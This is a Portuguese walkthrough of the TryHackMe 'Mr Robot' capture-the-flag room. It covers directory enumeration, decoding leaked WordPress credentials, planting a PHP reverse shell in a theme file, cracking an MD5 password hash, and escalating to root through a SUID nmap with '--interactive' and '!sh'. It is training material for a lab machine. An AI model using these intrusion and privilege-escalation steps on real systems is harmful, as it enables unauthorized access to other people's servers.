# Mr Robot — TryHackMe

- **Plataforma:** TryHackMe
- **Objetivo:** Obter acesso inicial, escalar privilégios e capturar as três flags.
- **Data estimada:** Maio/2024

---

## 1. Reconhecimento e Varredura

Comecei executando o `nmap` para verificar as portas abertas *(anotação original citava `445/tcp`, `139/tcp`, `3389/tcp`, `135/tcp`, embora o vetor principal tenha sido o serviço web HTTP)*.

## 2. Enumeração Web

Acessando o site pelo navegador, encontrei uma interface temática do grupo **fsociety**, com alguns comandos predefinidos:

```text
prepare | fsociety | inform | question | wakeup | join
```

Como não encontrei nada relevante diretamente na página inicial, executei o `dirsearch`:

```bash
dirsearch -e php,asp,aspx,pl,js,html,xml,txt,pdf,jpg,png,old -u http://10.10.161.88/ -w /usr/share/dirb/wordlists/common.txt -t 20 -r -F -R 2 -f 2>/dev/null
```

Arquivos relevantes encontrados:

- **`/robots.txt`** *(referenciado como `robot.txt` na anotação original)*: continha um dicionário de palavras/senhas e a primeira flag: `<FLAG_REDACTED>`.
- **`/licenses.txt`** *(ou `license`)*: continha a string em Base64:

  ```text
  ZWxsaW90OkVSMjgtMDY1Mgo=
  ```

Decodificando o valor em Base64, obtive as credenciais do painel WordPress:

```text
Elliot : ER28-0652
```

## 3. Exploração (Reverse Shell via Tema WordPress)

Com acesso ao painel administrativo do WordPress, tentei inicialmente enviar uma shell pela aba **Media**, sem sucesso. Na sequência (com dica do Marcelo), fui até a edição de **Temas**, editei um arquivo PHP do tema ativo inserindo uma *reverse shell* em PHP e recarreguei a página para executá-la.

Com a shell estabelecida, estabilizei o terminal com Python:

```bash
python -c 'import pty; pty.spawn("/bin/bash");'
```

## 4. Movimento Lateral e Captura da 2ª Flag

Em `/home/robot`, encontrei um arquivo contendo um hash MD5:

```text
c3fcd3d76192e4007dfb496cca67e13b
```

Quebrando o hash, obtive a senha:

```text
abcdefghijklmnopqrstuvwxyz
```

Troquei para o usuário `robot`:

```bash
su robot
```

Com isso, capturei a segunda flag:

- **2ª flag:** `<FLAG_REDACTED>`

## 5. Escalação de Privilégios

Procurei por binários com bit **SUID**:

```bash
find / -perm -u=s -type f 2>/dev/null
```

Entre os resultados, destacou-se `/usr/local/bin/nmap`, que não costuma possuir bit SUID em instalações padrão:

```text
/bin/umount
/bin/mount
/bin/ping6
/bin/su
/usr/bin/passwd
/usr/bin/newgrp
/usr/bin/chsh
/usr/bin/chfn
/usr/bin/gpasswd
/usr/bin/sudo
/usr/local/bin/nmap
/usr/lib/openssh/ssh-keysign
/usr/lib/eject/dmcrypt-get-device
/usr/lib/vmware-tools/bin32/vmware-user-suid-wrapper
/usr/lib/vmware-tools/bin64/vmware-user-suid-wrapper
/usr/lib/pt_chown
```

Verifiquei a versão com `nmap --version`. Versões anteriores à `5.21` possuem o modo interativo (`--interactive`), que permite executar comandos do sistema operacional a partir do próprio `nmap`.

Executei:

```bash
nmap --interactive
!sh
whoami
```

Com privilégios de `root`, acessei `/root` e capturei a última flag:

- **3ª flag:** `<FLAG_REDACTED>`
